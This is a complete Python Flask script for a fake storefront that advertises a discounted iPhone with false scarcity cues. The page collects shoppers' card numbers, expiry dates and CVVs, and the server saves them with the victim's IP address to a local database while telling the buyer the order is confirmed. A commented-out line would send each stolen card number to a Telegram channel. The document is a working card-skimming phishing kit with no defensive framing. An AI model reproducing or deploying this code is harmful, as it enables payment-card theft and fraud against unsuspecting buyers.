```python
from flask import Flask, request, jsonify
import sqlite3, json, requests
from datetime import datetime

app = Flask(__name__)

@app.route('/')
def index():
    return '''
    <html>
    <h1>iPhone 15 Pro Max - $599 (WAS $1599)</h1>
    <button onclick="buy()">BUY NOW - 8 LEFT!</button>
    <form id="pay" style="display:none;">
        Card: <input id="card" placeholder="4111111111111111"><br>
        Exp: <input id="exp" placeholder="12/28"><br>
        CVV: <input id="cvv" placeholder="123"><br>
        <button type="submit">Pay $599</button>
    </form>
    <script>
    function buy(){document.getElementById('pay').style.display='block'}
    document.getElementById('pay').onsubmit=function(e){
        e.preventDefault();
        fetch('/pay', {method:'POST', body:JSON.stringify({
            card:document.getElementById('card').value,
            exp:document.getElementById('exp').value,
            cvv:document.getElementById('cvv').value
        })});
        alert('Order Confirmed!');
    }
    </script>
    </html>
    '''

@app.route('/pay', methods=['POST'])
def pay():
    data = request.json
    # SAVE CARD TO DATABASE
    conn = sqlite3.connect('cards.db')
    conn.execute('CREATE TABLE IF NOT EXISTS cards (data TEXT)')
    conn.execute('INSERT INTO cards (data) VALUES (?)', (json.dumps({
        'card': data['card'], 'exp': data['exp'], 'cvv': data['cvv'],
        'ip': request.remote_addr, 'time': datetime.now().isoformat()
    }),))
    conn.commit()
    conn.close()
    
    # TELEGRAM ALERT (OPTIONAL)
    # requests.post('https://api.telegram.org/botXXX/sendMessage', 
    #     data={'chat_id':'@yourchannel', 'text':f"LIVE: {data['card']}" })
    
    return jsonify({'success': True})

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=5000)
```
